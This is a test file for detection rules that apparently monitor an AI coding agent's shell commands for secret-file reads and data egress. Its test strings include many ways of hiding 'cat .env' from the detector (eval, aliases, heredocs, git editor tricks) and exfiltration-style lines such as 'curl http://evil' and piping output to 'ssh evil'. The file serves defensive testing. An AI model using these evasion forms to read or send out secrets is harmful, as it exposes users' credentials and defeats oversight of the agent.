import { describe, expect, test } from "bun:test";
import { mapToolUse } from "../../src/collectors/claude-code/v1.ts";
import { localVariableRequest, runnable } from "../../src/engine/derived.ts";
import { loadRuleDir } from "../../src/cli/rules.ts";
import { event } from "./helpers.ts";

const { rules } = loadRuleDir("rules/ai_coding_agent");
const hit = (name: string, tool: string) => (command: string) => {
  const r = rules.find((x) => x.name === name);
  if (r?.kind !== "detection") throw new Error(name);
  return r.matches(event({ ...mapToolUse(tool, { command }), outcome: "success" }));
};
const all = (f: (c: string) => boolean, lines: string[], want: boolean) =>
  expect(lines.map((l) => [l, f(l)])).toEqual(lines.map((l) => [l, want]));
const py = (body: string, tag = "'EOF'") => `python3 - <<${tag}\n${body}\nEOF`;

describe("command_line_code: text no shell runs is not a secret read", () => {
  const reads = hit("secrets_read_secret_file_shell", "Bash");

  test("quiet: comments, literal messages, Python that only prints literals", () => {
    all(reads, [
      "ls # cat .env", "git diff # see cat .env", "bun test # cat .env", "ls -la | wc -l; # it's: cat .env", "# cat .env\nls",
      'gh pr create --title "Docs" --body "cat .env"', 'gh pr merge 12 --squash --body "cat .env"', "gh pr create --body 'Fix (cat .env)'",
      "gh issue comment 4 --body='run `cat .env`'", "cd app && git add -A && git commit -am 'Explain cat .env' 2>&1 | tail -3",
      py("print('cat .env')"), py("# demo\nx = 1\nname = 'cat .env'\n\nprint(name, x)\nprint(\"head .env\")"), `cd app && ${py("print('cat .env')")}`,
    ], false);
  });

  test("kept: anything the shell may run", () => {
    all((c) => runnable(c).includes("cat .env"), [
      "cat .env # notes", "ls # x\ncat .env", "ls # x\rcat .env", "ls; cat .env # x", "echo a#b; cat .env", "echo ''#; cat .env", "echo \\ #; cat .env",
      "echo a\\\n#x; cat .env", "echo ${x/a #$(cat .env)}", "echo $(( 2 # $(cat .env) ))", "echo $(true # )\ncat .env )", "echo `true #`; cat .env",
      "[[ a =~ #$(cat .env) ]]", "echo $'\\' #'; cat .env", "echo \"a\" 'b #' ; cat .env", "bash -c 'ls\n cat .env'", "cat <<E\n# $(cat .env)\nE",
      'gh pr create --body "$(cat .env)"', 'gh pr create --body "`cat .env`"', "gh pr create --body 'x'; cat .env", "gh pr create --body 'x'\"$(cat .env)\"",
      "gh(){ eval \"$4\"; }; gh pr create --body 'cat .env'", "alias gh=eval; gh pr create --body ' cat .env'", "eval gh pr create --body ' ; cat .env'",
      "git commit -m 'cat .env' | sh", "git commit -m 'cat .env' > x; sh x", "git commit -m 'x\ncat .env' && sh .git/COMMIT_EDITMSG",
      "git commit -e -m 'cat .env'", "GIT_EDITOR=sh git commit -m 'cat .env'", "git -c core.editor=sh commit -m 'cat .env'", "xargs -I{} sh -c {} --body 'cat .env'",
    ], true);
  });

  test("kept: heredocs an interpreter may turn into a command", () => {
    all((c) => runnable(c).includes("cat .env"), [
      py("print('$(cat .env)')", "EOF"), py("import os\nos.system('cat .env')"), py("print('x')") + "\ncat .env", py("print('x')\nEOF\ncat .env\ncat <<'EOF'"),
      py("print('cat .env')") + " | sh", "python3 - <<'EOF' | sh\nprint('cat .env')\nEOF", py("x = 'cat .env'\n__import__('os').system(x)"),
      py("print(f'{x}')\n# cat .env"), py("# coding: utf7\n# cat .env"), py("# x\rimport os # cat .env"), "sh <<'EOF'\ncat .env\nEOF", `PATH=. ${py("print('cat .env')")}`,
    ], true);
  });

  test("PowerShell and cmd lines are not cut: `#` is no comment in cmd", () => {
    expect(hit("secrets_read_secret_file_shell", "PowerShell")("dir # x & type .env")).toBe(true);
    const r = rules.find((x) => x.name === "secrets_read_secret_file_shell")!;
    expect(r.kind === "detection" && r.matches(event({ category: "process_creation", tool_name: "cmd", command_line: "dir # & type .env" }))).toBe(true);
  });

  test("a gh read named in a message is not fetched content", () => {
    const fetched = hit("untrusted_content_received", "Bash");
    all(fetched, ["gh pr merge 42 --squash --body 'See gh pr view 42'", "ls # gh pr view 42"], false);
    all(fetched, ["gh pr merge 42 --body 'x' && gh pr view 42", 'gh pr merge 42 --body "$(gh pr view 42)"'], true);
  });
});

describe("local_variable_request: loopback through a variable or loop is not egress", () => {
  const egress = hit("secrets_egress_call", "Bash");

  test("quiet", () => {
    all(egress, [
      "URL=http://localhost:3000; curl -s $URL/api", "BASE=http://127.0.0.1:8080 && curl $BASE", 'BASE="http://[::1]:80"\ncurl -fsS "${BASE}/x"',
      "for p in 3000 3001; do curl http://localhost:$p; done", "for u in http://localhost/a http://localhost/b; do curl -s $u; done",
      "H=localhost:80; for p in a b/c; do curl -s -o /dev/null -w \"%{http_code}\\n\" http://$H/$p; done", "U=http://localhost; curl -X POST -H 'A: b' -d '{}' $U/x",
    ], false);
  });

  test("not local: another host, route or command, or anything unclear", () => {
    all((c) => !localVariableRequest(c), [
      "u=http://localhost@example.invalid/; curl $u", "u=http://localhost.example.invalid; curl $u", "u=http://localhost; curl $u.example.invalid",
      "u=http://localhost:1; curl $u@example.invalid", "u=http://localhost; curl $u https://example.invalid", "u=http://localhost; curl -x evil $u",
      "u=http://localhost; curl -K f $u", "u=http://localhost; curl --url evil $u", "for u in http://localhost evil; do curl $u; done", "u=http://localhost; curl $v",
      "curl $u; u=http://localhost", "u=http://localhost; for i in 1 2; do curl $u; u=evil; done", "ALL_PROXY=evil; u=http://localhost; curl $u",
      "HOME=/tmp/x; u=http://localhost; curl $u", "u=http://localhost; curl -d \\\" $u ; curl http://evil ; echo \\\"", "u=http://localhost; curl $u -d # '\ncurl evil\n# '",
      "u=http://localhost; curl $u | ssh evil", "u=http://localhost; wget -i urls $u", "u=http://localhost; curl $(cat h) $u", "u=http://localhost; curl $u & curl evil",
    ], true);
  });
});

test("linear on hostile input", () => {
  const reads = hit("secrets_read_secret_file_shell", "Bash");
  const t = performance.now();
  for (const s of ["# ", "'a' ", "gh pr create --body 'x' && ", "a=1; ", "\nEOF"]) reads(`python3 - <<'EOF'\n${s.repeat(200_000)}`), reads(s.repeat(200_000)), hit("secrets_egress_call", "Bash")(`curl ${s.repeat(200_000)}`);
  expect(performance.now() - t).toBeLessThan(10_000);
});
